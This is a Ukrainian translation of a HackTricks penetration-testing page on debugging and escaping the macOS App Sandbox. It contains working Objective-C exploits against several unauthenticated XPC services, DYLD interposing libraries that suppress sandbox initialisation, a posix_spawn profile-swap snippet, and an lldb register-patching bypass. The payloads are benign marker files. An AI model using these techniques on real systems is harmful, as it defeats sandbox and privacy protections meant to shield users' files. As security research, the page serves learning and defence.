# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>Налагодження та обхід пісочниці macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Процес завантаження пісочниці

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Зображення з <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

На попередньому зображенні можна побачити, **як завантажується пісочниця** , коли запускається застосунок із правом **`com.apple.security.app-sandbox`** .

Компілятор зв’яже `/usr/lib/libSystem.B.dylib` із бінарним файлом.

Потім **`libSystem.B`** викликає кілька функцій, доки **`xpc_pipe_routine`** не надішле права застосунку до **`securityd`**. Securityd перевіряє, чи слід помістити процес у карантин усередині пісочниці, і, якщо так, поміщає його туди.\
Нарешті, пісочниця активується викликом **`__sandbox_ms`**, який викликає **`__mac_syscall`**.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Можливі способи обходу

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Обхід атрибута карантину

До **файлів, створених процесами в пісочниці** , додається **атрибут карантину** , щоб запобігти виходу з пісочниці: якщо скинути новий застосунок і спробувати запустити його, прапорець карантину заблокує запуск. Отже, **якщо вдасться скинути файл або теку *без* атрибута карантину, можна вийти з App Sandbox** — достатньо скинути пакет `.app` і запустити його за допомогою `open`, адже новий процес працюватиме під керуванням LaunchServices, а не у вашій пісочниці.

Надійний спосіб виконати **скидання без карантину** — попросити **інший процес створити файл за вас**. Як описано в [**Новій ері обходів пісочниці macOS**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) Міккі Джіна, **App Sandbox** позначає скинуті файли атрибутом карантину, а **служби XPC, що працюють у пісочниці служб, цього не роблять**. Тому кілька неавтентифікованих служб XPC можна було використовувати як примітив для «відмивання карантину»:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) і **CVE-2023-32414** (`ArchiveService`): розпаковують архів, переданий застосунком у пісочниці, у вибране місце, **не переносячи атрибут xattr карантину** на розпакований вміст.
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): обхід шляху в `submitSignpostDataWithConfig:` давав змогу створювати **довільні теки без карантину**, чого достатньо, щоб побудувати структуру цілого пакета `.app` за межами контейнера.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): підключає DMG-файл із карантином, **не поміщаючи отриманий пристрій у карантин**, тож застосунки на змонтованому томі можна запускати.

> [!TIP]
> Під час розпакування зазвичай **скидається біт дозволу на виконання**. Обхідний спосіб, використаний у CVE-2023-27944, полягав у тому, щоб розмістити **символічне посилання** на наявний підписаний системний бінарний файл (наприклад, `/System/Library/CoreServices/Automator Application Stub`) як основний виконуваний файл пакета. Так його можна запускати без потреби встановлювати `+x` для скинутого файла.

> [!CAUTION]
> Причина, чому це працює, полягає в тому, що перевірка керується **прапорцем елемента, який запускається**: *«Коли застосунок або інший виконуваний код запускається з Finder чи графічного інтерфейсу, macOS перевіряє його прапорець карантину перед завантаженням»*, і лише після цього *«передає його Gatekeeper для повної перевірки безпеки під час першого запуску»* ([Пояснення: карантин](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Якщо в пакета, який ви запускаєте, немає прапорця, перевірка Gatekeeper не відбудеться — саме цей примітив і забезпечують описані вище CVE.<sup>[[5]](#references)</sup>
>
> Зауважте, що можна було б скористатися й пакетом `.app`, якому вже дозволено запуск (він має xattr карантину з прапорцем «дозволено запуск»), але тепер записувати всередину пакетів **`.app`** не можна, якщо у вас немає привілейованих дозволів TCC (а в пісочниці їх не буде).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Зловживання функцією Open

У [**останніх прикладах обходу пісочниці Word**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) можна побачити, як функцією CLI **`open`** можна зловживати для обходу пісочниці.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Агенти/демони запуску

Навіть якщо застосунок **призначений для роботи в пісочниці** (`com.apple.security.app-sandbox`), обхід пісочниці можливий, якщо його, наприклад, **запустити з агента запуску** (`~/Library/LaunchAgents`).\
Як пояснюється в [**цій публікації**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818), якщо ви хочете забезпечити постійне виконання ізольованого застосунку, можна налаштувати його автоматичний запуск як агента запуску й, можливо, впровадити шкідливий код за допомогою змінних середовища DyLib.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Зловживання місцями автоматичного запуску

Якщо ізольований процес може **записувати** у місце, звідки **згодом бінарний файл запустить неізольований застосунок**, він зможе **вийти з пісочниці, просто розмістивши** там цей бінарний файл. Прикладами таких місць є `~/Library/LaunchAgents` і `/System/Library/LaunchDaemons`.

Для цього може знадобитися навіть **2 кроки**: запустити свій код у процесі з **менш обмежувальною пісочницею** (`file-read*`, `file-write*`), щоб він записав дані в місце, звідки його буде **запущено поза пісочницею**.

Перегляньте цю сторінку про **місця автоматичного запуску**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Зловживання іншими процесами

Якщо з ізольованого процесу ви можете **скомпрометувати інші процеси** , що працюють у менш обмежувальних пісочницях (або взагалі без них), ви зможете вийти за межі їхніх пісочниць:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Доступні системні та користувацькі служби Mach

Пісочниця також дозволяє взаємодіяти з певними **службами Mach** через XPC, визначені в профілі `application.sb`. Якщо вам вдасться **зловживати** однією з цих служб, можливо, ви зможете **вийти з пісочниці**.

Як зазначено в [цьому описі](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), інформація про служби Mach зберігається у файлі `/System/Library/xpc/launchd.plist`. Щоб знайти всі системні та користувацькі служби Mach, виконайте пошук у цьому файлі за рядками `<string>System</string>` і `<string>User</string>`.<sup>[[4]](#references)</sup>

Крім того, можна перевірити, чи доступна служба Mach ізольованому застосунку, викликавши `bootstrap_look_up`:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Доступні служби Mach у домені PID

Уперше ці служби Mach використали для [виходу з пісочниці в цьому описі](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). На той час **усі служби XPC, потрібні** застосунку та його фреймворку, були видимі в домені PID застосунку (це служби Mach, у яких `ServiceType` має значення `Application`).<sup>[[4]](#references)</sup>

Щоб **зв’язатися зі службою XPC у домені PID**, достатньо зареєструвати її в застосунку за допомогою такого рядка:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Крім того, усі служби Mach типу **Application** можна знайти, виконавши пошук у файлі `System/Library/xpc/launchd.plist` за рядком `<string>Application</string>`.

Ще один спосіб знайти доступні служби XPC — перевірити служби в:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

Кілька прикладів зловживання цією технікою наведено в [**оригінальному описі**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), а нижче подано деякі з них у стислому вигляді.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Цей сервіс дозволяє будь-які XPC-з’єднання, завжди повертаючи `YES`, а метод `runTask:arguments:withReply:` виконує довільну команду з довільними параметрами.

Експлойт був «таким простим»:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Цей XPC-сервіс дозволяв підключатися будь-якому клієнту, завжди повертаючи `YES`, а метод `createZipAtPath:hourThreshold:withReply:` приймав шлях до теки й стискав її у ZIP-файл.

Отже, можна створити фальшиву структуру тек програми, стиснути її, а потім розпакувати й запустити, щоб вийти з пісочниці, оскільки нові файли не матимуть атрибута карантину.

Експлойт:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Цей XPC-сервіс надає XPC-клієнту доступ на читання й запис до довільної URL-адреси через метод `extendAccessToURL:completion:`, який приймав будь-яке з’єднання. Оскільки XPC-сервіс має повний доступ до диска (FDA), цими дозволами можна скористатися, щоб повністю обійти TCC.

Експлойт:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Статична компіляція та динамічне компонування

[**Це дослідження**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) виявило два способи обійти пісочницю. Пісочниця застосовується в просторі користувача під час завантаження бібліотеки **libSystem** . Якщо бінарний файл міг уникнути її завантаження, він ніколи не потрапляв би до пісочниці:<sup>[[2]](#references)</sup>

- Якби бінарний файл був **повністю статично скомпільований**, він міг би уникнути завантаження цієї бібліотеки.
- Якщо **бінарному файлу не потрібно завантажувати жодних бібліотек** (оскільки компонувальник також міститься в libSystem), йому не доведеться завантажувати libSystem.

### <span class="translation-source-anchor" id="shellcodes"></span>Шелл-коди

Зауважте, що **навіть шелл-коди** для ARM64 потрібно компонувати з `libSystem.dylib`:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Обмеження, що не успадковуються

Як пояснено в **[додатковому розділі цього матеріалу](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** , обмеження пісочниці на кшталт:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

можна обійти, запустивши, наприклад, новий процес:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Однак, звісно, цей новий процес не успадкує права доступу чи привілеї батьківського процесу.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>Заміна успадкованої пісочниці атрибутами spawn (старі версії macOS)

Звичайний дочірній процес `posix_spawn()` успадковує пісочницю батьківського процесу. У збірках macOS до виправлення, випущеного в лютому 2026 року, процес у пісочниці натомість міг передати **назву вбудованого профілю** політиці MAC `Sandbox` через `posix_spawnattr_setmacpolicyinfo_np()`. Тоді дочірній процес отримував цей профіль *замість* обмежень батьківського процесу. Вбудований профіль `no-network` усе одно дозволяв доступ до домашньої теки користувача, тож дочірній процес, наприклад `/bin/bash`, міг працювати з файлами, до яких батьківський процес у App Sandbox не мав доступу. Це відрізняється від способу через [LaunchServices `open`](#not-inherited-restrictions), за якого процес запускає окремий сервіс. Загальний шлях передавання даних описано в розділі [Атрибути запуску, специфічні для політики MAC](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input).<sup>[[7]](#references)</sup>

Щоб перевірити межі на **ізольованому хості macOS, на якому відтворюється проблема**, створіть нешкідливий файл-маячок у домашньому каталозі поза контейнером програми. Спочатку запустіть той самий дочірній процес зі звичайного ізольованого батьківського процесу за допомогою звичайного `posix_spawn()`, а потім — із блобом атрибутів запуску Sandbox, що вибирає `no-network`; порівняйте, чи може дочірній процес прочитати файл-маячок. У наведеному нижче фрагменті використовуються приватне визначення `sandbox_spawnattr_t` і оголошення функцій із [прикладу програми запуску](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec) Siguza. Під час інтеграції в тестову програму додайте звичайну обробку помилок.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

Успішне повернення `posix_spawn()` не доводить, що ізоляцію обійдено: перевірте **фактичний доступ дочірнього процесу до файлів** і порівняйте його зі звичайним дочірнім процесом. У виправлених системах запит на вбудований профіль від уже ізольованого процесу відхиляється, якщо він не має приватного ентайтлмента `com.apple.private.security.sandbox-spawnattrs`. Не вважайте цю історичну поведінку актуальним способом обходу.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Ентайтлменти

Зауважте, що деякі **дії** можуть бути **дозволені в пісочниці** , якщо програма має певний **ентайтлмент**, як-от:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Обхід через інтерпозинг

Докладніше про **інтерпозинг** :


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Перехоплення `_libsecinit_initializer`, щоб запобігти роботі пісочниці

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Перехоплення `__mac_syscall`, щоб запобігти роботі пісочниці

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>Налагодження та обхід пісочниці за допомогою lldb

Скомпілюймо програму, яку має бути ізольовано в пісочниці:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Потім скомпілюйте програму:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Програма спробує **прочитати** файл **`~/Desktop/del.txt`**, що **не дозволено пісочницею**.\
> Створіть там файл: щойно пісочницю буде обійдено, програма зможе його прочитати:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Налагодьмо програму, щоб побачити, коли завантажується пісочниця:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Навіть після обходу пісочниці TCC** запитає користувача, чи дозволити процесу читати файли з робочого столу

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Джонатан Левін — Пісочниця Apple: глибше в трясовину (слайди HITB GSEC 2016)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Саагар Джа — Обхід пісочниці Mac App Store](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Джонатан Левін — Пісочниця Apple: глибше в трясовину (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Міккі Джин — Нова ера обходів пісочниці macOS](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (скидання файлів без карантину через служби XPC: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [Компанія Eclectic Light — пояснення: карантин](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety — CVE-2023-26818 (пісочниця): обхід macOS TCC за допомогою Telegram із використанням ін’єкції DyLib (частина 2)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [Вихід із пісочниці Apple шляхом запуску виконуваного файла](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza — sandbox-exec для вбудованих профілів](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
